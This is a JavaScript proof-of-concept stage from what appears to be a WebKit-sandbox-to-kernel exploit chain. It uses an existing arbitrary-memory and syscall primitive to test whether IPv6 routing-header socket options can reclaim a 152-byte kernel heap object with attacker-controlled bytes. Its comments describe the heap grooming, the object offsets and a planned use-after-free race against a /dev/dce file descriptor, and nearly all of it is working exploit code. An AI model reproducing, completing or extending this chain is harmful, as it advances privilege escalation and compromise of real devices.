// Finding 7 (stage 1) — RTHDR reclaim-mechanics + sandbox-reachability probe.
//
// SAFE, no race, no dce: confirms the chosen reclaim primitive actually works
// from the WebKit sandbox before building the threaded race PoC. Checks:
//   1. socket(AF_INET6) is permitted in the sandbox,
//   2. setsockopt(IPPROTO_IPV6, IPV6_RTHDR, buf, 152) is accepted (ret 0) — i.e.
//      ip6_setpktopt mallocs L=152 (the 256 kmem bucket, matching the 0x98 dce
//      softc) of M_IP6OPT and verbatim-copies our bytes, non-privileged,
//   3. getsockopt reads the sticky rthdr back with our marker intact — proving
//      the object persists in the kernel with attacker-controlled content at the
//      offsets F7 needs (knlist fields live at buffer offset >=0x30).
// If all three pass, the F7 reclaim groom is real; stage 2 adds the kevent(-13)/
// close race against a /dev/dce fd and detects the UAF via getsockopt readback of
// a kernel pointer written at offset 0x30 (knlist_add) — no CFI call, no panic.
//
// Swap over payload.js; restore with cp payload.bak.js payload.js.

const SYS_SOCKET = 0x61;
const SYS_SETSOCKOPT = 0x69;
const SYS_GETSOCKOPT = 0x76;
// AF_INET6 (28) and SOCK_DGRAM (2) are core.js globals — do NOT redeclare.
const IPPROTO_IPV6 = 41;
const IPV6_RTHDR = 51;
const RTHDR_LEN = 152; // =0x98: (ip6r_len+1)*8 with ip6r_len=0x12; matches the dce softc size exactly (256 kmem bucket)
const MARKER_OFF = 0x38; // where kl_lock would sit (O+0x38); must round-trip

let f7 = null;

function poc_syscall(id, args = []) {
  return { rax: id, address: native_context.targets.syscall_wrapper, args: args };
}

function poc_run() {
  const backing = native_context.stage.backing;

  // Valid type-0 routing header: nxt=0, len=0x12 (=>L=152), type=0, segleft=0;
  // reserved +4..7 = 0. Offsets >=8 are stored verbatim (the F7 arbitrary region).
  const buf = malloc(RTHDR_LEN);
  for (let i = 0; i < RTHDR_LEN; i += 8) write64(buf + i, 0);
  write8(buf + 0, 0); // ip6r_nxt
  write8(buf + 1, 0x12); // ip6r_len (even, non-zero)
  write8(buf + 2, 0); // ip6r_type = 0
  write8(buf + 3, 0); // ip6r_segleft = 0
  // marker at the kl_lock offset so we confirm the F7-relevant bytes round-trip.
  write64(buf + MARKER_OFF, 0x4637504231484b4cn); // "LKH1BP7F" (LE)

  const out = malloc(0x100);
  for (let i = 0; i < 0x100; i += 8) write64(out + i, 0);
  const outlen = malloc(4);
  write32(outlen, 0x100);

  // slots: 0 getpid, 1 socket, 2 setsockopt, 3 getsockopt
  const sock = poc_syscall(SYS_SOCKET, [AF_INET6, SOCK_DGRAM, 0]);
  sock.socket = true;
  const set = poc_syscall(SYS_SETSOCKOPT, [0, IPPROTO_IPV6, IPV6_RTHDR, buf, RTHDR_LEN]);
  set.fd = true;
  const get = poc_syscall(SYS_GETSOCKOPT, [0, IPPROTO_IPV6, IPV6_RTHDR, out, outlen]);
  get.fd = true;

  f7 = { out_off: out - backing, outlen_off: outlen - backing };
  return [sock, set, get];
}

function q(off) {
  const lo = stage_view.getUint32(off, true);
  const hi = stage_view.getUint32(off + 4, true);
  return (BigInt(hi) << 32n) | BigInt(lo);
}

function poc_main() {
  if (!f7) {
    beacon('F7PROBE', 'state missing');
    flush_beacons();
    return;
  }
  const slot = (i) => stage_view.getInt32(RESULT_OFF + i * 8, true);
  const s = slot(1);
  const setret = slot(2);
  const getret = slot(3);
  const got_len = stage_view.getUint32(f7.outlen_off, true);
  const marker = q(f7.out_off + MARKER_OFF);

  beacon('F7PROBE', `socket=${s} setsockopt=${setret} getsockopt=${getret} got_len=${got_len} marker=0x${marker.toString(16)}`);
  flush_beacons();

  let verdict;
  if (s < 0) {
    verdict = 'AF_INET6 BLOCKED (socket failed) — RTHDR reclaim unreachable from sandbox';
  } else if (setret !== 0) {
    verdict = `RTHDR REJECTED (setsockopt ret=${setret}) — reclaim carrier fails`;
  } else if (getret === 0 && marker === 0x4637504231484b4cn) {
    verdict = 'RECLAIM-CARRIER OK (RTHDR set+persisted+readback; 256-bucket controlled object confirmed)';
  } else if (setret === 0) {
    verdict = `RTHDR SET OK but readback unverified (getret=${getret} marker=0x${marker.toString(16)})`;
  } else {
    verdict = 'UNEXPECTED';
  }
  beacon('F7PROBE', `VERDICT ${verdict}`);
  flush_beacons();
}
